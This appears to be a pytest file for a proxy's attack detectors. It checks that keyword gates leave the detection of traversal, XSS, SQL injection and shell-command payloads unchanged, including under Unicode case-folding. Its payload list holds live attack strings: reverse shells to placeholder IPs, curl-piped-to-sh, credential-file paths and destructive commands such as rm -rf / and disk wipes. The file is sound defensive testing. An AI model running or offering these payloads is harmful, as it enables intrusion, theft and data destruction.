"""Performance round 1 of 0.2.83 (the connection proxy): the attack patterns' regular expressions are run over every form of
every place of a request - 400 ms for a 100 KB body of code, up to the 0.5 s the search may take, after which what is left
passes unread. A pattern that cannot match a text (it names words every match contains: "script", "sleep", "://") is no longer
run over it (runtime.py ATTACK_*_GATES, the two long alternations of command words by the words the text has). What is found
is what the patterns find: the gated detectors are compared with the ungated ones below, on texts built from the gates' own
words and the payloads of the patterns - in every case, and with the letters a regular expression folds that lower casing does
not (U+0131 for i, U+017F for s, U+212A for k)."""
import importlib.util
import random
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parents[1]
SPEC = importlib.util.spec_from_file_location("runtime_for_test_attack_gates", ROOT / "sandbox" / "runtime.py")
rt = importlib.util.module_from_spec(SPEC)
SPEC.loader.exec_module(rt)

TUPLES = {"ATTACK_TRAVERSAL": "ATTACK_TRAVERSAL_GATES", "ATTACK_XSS": "ATTACK_XSS_GATES", "ATTACK_SQLI": "ATTACK_SQLI_GATES"}
DETECTORS = (rt.attack_traversal, rt.attack_xss, rt.attack_sqli, rt.attack_commands)

PAYLOADS = [
    "../../etc/passwd", "..\\..\\windows\\win.ini", "/etc/shadow", "/proc/self/environ", "/var/log/auth.log", "/root/.bashrc",
    "/home/bob/.ssh/id_rsa", "x/.htaccess", "/.git/config", "WEB-INF/web.xml", "wp-config.php", "C:\\Windows\\System32\\config",
    "boot.ini", "inetpub\\wwwroot", "/.env", ".aws/credentials", "php://filter/convert.base64-encode", "FILE:///etc/hosts",
    "data://text/plain;base64,AA", "\\\\host\\share", "expect://id",
    "<script>alert(1)</script>", "<svg onload=alert(1)>", "<img src=x onerror=alert(1)>", "javascript:alert(1)", "alert(document.cookie)",
    "String.fromCharCode(88)", "document.write(1)", "--!><", "javascript:/*", "x */ /* y */ (",
    "1' OR '1'='1", "1 UNION ALL SELECT null", "' --", "1; SELECT SLEEP(5)", "pg_sleep(5)", "WAITFOR DELAY '0:0:5'",
    "extractvalue(1,concat(0x7e,version()))", "floor(rand(0)*2)", "information_schema.tables", "@@version", "sys.databases",
    "master.dbo.sysdatabases", "v$version", "pg_catalog.pg_tables", "mysql.user", "AND ASCII(SUBSTRING(x,1,1))>1", "IF(1=1,SLEEP(1),0)",
    "CASE WHEN 1=1 THEN 1 END", "' ORDER BY 3--", "randomblob(100000000)", "generate_series(1,1000000)", "benchmark(5000000,md5(1))",
    ";id", "| whoami", "&& curl http://x | sh", "`id`", "$(id)", "nc -e /bin/sh 1.2.3.4 4444", "bash -i >& /dev/tcp/1.2.3.4/9 0>&1",
    "mkfifo /tmp/f", "socat tcp:1.1.1.1:1 exec:sh", "python3 -c 'import socket'", "perl -e 'use Socket'", "php -r 'fsockopen'",
    "powershell -enc AAAA", "${IFS}cat${IFS}/etc/passwd", "{cat,/etc/passwd}", "wh''oami", "rm -rf /", "mkfs.ext4 /dev/sda",
    "dd if=/dev/zero of=/dev/sda", ":(){ :|:& };:", "> /dev/sda", "echo x > /etc/passwd", "; reboot", "sudo poweroff", "shutdown -h now",
    "chmod -R 777 /", "format c:", "find / -delete", "kubectl delete ns x", "git push --force", "docker rm -f x", "flushall",
    "python -c 'import os; os.remove(1)'", "xargs rm", "iptables -F", "crontab -r", "remove-item x -recurse", "telinit 0",
]
NOISE = ["hello", "world", "some text here", "item 42", "x=1&y=2", "name", "value", "/usr/lib/python3/site-packages/x.py", "https://example.org/a",
         "select a from b", "def f(x):", "return x+1", "a, b, c", "\n", " ", "\t", "{", "}", "$", "'", '"', "(", ")", ";", "|", "&", "<", ">", "-", "+",
         "ı", "ſ", "\u212a", "é", "日本語", "\x00", "..", "./", "//", "\\", "and", "or", "on", "if", "case", "order", "union", "sys", "master"]
NEEDLES = sorted({needle for gates in (rt.ATTACK_TRAVERSAL_GATES, rt.ATTACK_XSS_GATES, rt.ATTACK_SQLI_GATES,
                                       rt.ATTACK_COMMAND_GATES)
                  for needles in gates.values() for needle in needles}
                 | {word for words in rt.ATTACK_COMMAND_FIRST_WORDS.values() for word in words} | {"()", "/dev/", ">/", "> /"})


def folded(text, rng):
    """TEXT with letters in random case, and where a regular expression's folding is not lower casing: i as U+0131, s as U+017F, k as U+212A."""
    out = []
    for char in text:
        pick = rng.random()
        if char.isalpha() and pick < 0.25:
            char = char.upper()
        elif pick < 0.28:
            char = {"i": "\u0131", "s": "\u017f", "k": "\u212a"}.get(char.lower(), char)
        out.append(char)
    return "".join(out)


def corpus(seed, count):
    rng = random.Random(seed)
    for _ in range(count):
        parts = [rng.choice(rng.choice((PAYLOADS, NOISE, NEEDLES, NEEDLES))) for _ in range(rng.randint(1, 7))]
        yield folded("".join(part + rng.choice(("", " ", " ", ";", "\n", "/", "=")) for part in parts), rng)


def ungated(monkeypatch):
    for gates in TUPLES.values():
        monkeypatch.setattr(rt, gates, {})
    monkeypatch.setattr(rt, "attack_command_may", lambda label, low, words: True)


def test_every_gate_names_a_pattern():
    for patterns, gates in TUPLES.items():
        labels = {label for label, _ in getattr(rt, patterns)}
        assert set(getattr(rt, gates)) <= labels, gates
    assert set(rt.ATTACK_COMMAND_GATES) | set(rt.ATTACK_COMMAND_FIRST_WORDS) <= {label for label, _ in rt.ATTACK_COMMANDS}
    assert all(needle == needle.lower() and needle.isascii() for gates in (rt.ATTACK_TRAVERSAL_GATES, rt.ATTACK_XSS_GATES,
                                                                              rt.ATTACK_SQLI_GATES, rt.ATTACK_COMMAND_GATES)
               for needles in gates.values() for needle in needles)


def test_the_gated_detectors_find_what_the_ungated_ones_find(monkeypatch):
    texts = list(corpus(20260601, 2500)) + PAYLOADS + [payload.upper() for payload in PAYLOADS] + NOISE
    gated = [[detect(text) for detect in DETECTORS] for text in texts]
    ungated(monkeypatch)
    plain = [[detect(text) for detect in DETECTORS] for text in texts]
    assert gated == plain
    assert sum(1 for found in plain for result in found if result) > 400  # (the corpus is not all quiet)


def test_every_payload_is_still_found_by_its_detector(monkeypatch):
    found = {detect: {label for text in PAYLOADS for label, _, _ in detect(text)} for detect in DETECTORS}
    ungated(monkeypatch)
    assert found == {detect: {label for text in PAYLOADS for label, _, _ in detect(text)} for detect in DETECTORS}
    assert {"dot-dot", "sensitive-file", "wrapper"} <= found[rt.attack_traversal]
    assert {"drop"} <= {label for label, _, _ in rt.attack_destructive_sql("DROP TABLE users;")}


class Counting:
    """A pattern that counts its searches."""
    calls = 0

    def __init__(self, pattern):
        self.pattern = pattern

    def search(self, text):
        type(self).calls += 1
        return self.pattern.search(text)


def count_searches(monkeypatch, text):
    for name in TUPLES | {"ATTACK_COMMANDS": 0}:
        monkeypatch.setattr(rt, name, tuple((label, Counting(pattern)) for label, pattern in getattr(rt, name)))
    Counting.calls = 0
    for detect in DETECTORS:
        detect(text)
    return Counting.calls


def test_a_text_without_their_words_runs_none_of_the_gated_patterns(monkeypatch):
    quiet = "Some perfectly ordinary text here: a description of item 42, with words but no payload.\n" * 50
    with monkeypatch.context() as scope:
        ungated(scope)
        ungated_calls = count_searches(scope, quiet)
    assert ungated_calls >= 15
    # (what has no word to gate on is run: tautology, the event handler, javascript-url, separator-command ...)
    assert count_searches(monkeypatch, quiet) <= ungated_calls // 2


def test_a_text_with_a_word_runs_its_pattern(monkeypatch):
    monkeypatch.setattr(rt, "ATTACK_TRAVERSAL", tuple((label, Counting(pattern)) for label, pattern in rt.ATTACK_TRAVERSAL))
    Counting.calls = 0
    assert rt.attack_traversal("a ../ b") == [("dot-dot", 2, 5)]
    assert Counting.calls == 2  # (dot-dot and the NUL byte: "..", not a path, not a wrapper)
    Counting.calls = 0
    assert [label for label, _, _ in rt.attack_traversal("php://filter")] == ["wrapper"]


def test_a_text_that_is_not_ascii_goes_unfiltered():
    """U+0131 is an i to a regular expression (case-insensitive) and no i lower cased: the gate leaves such a text alone."""
    assert rt.attack_ascii_low("file:///etc/hosts") == "file:///etc/hosts"
    assert rt.attack_ascii_low("f\u0131le:///etc/hosts") is None
    assert [label for label, _, _ in rt.attack_traversal("f\u0131le:///x")] == [label for label, pattern in rt.ATTACK_TRAVERSAL
                                                                                if pattern.search("f\u0131le:///x")]
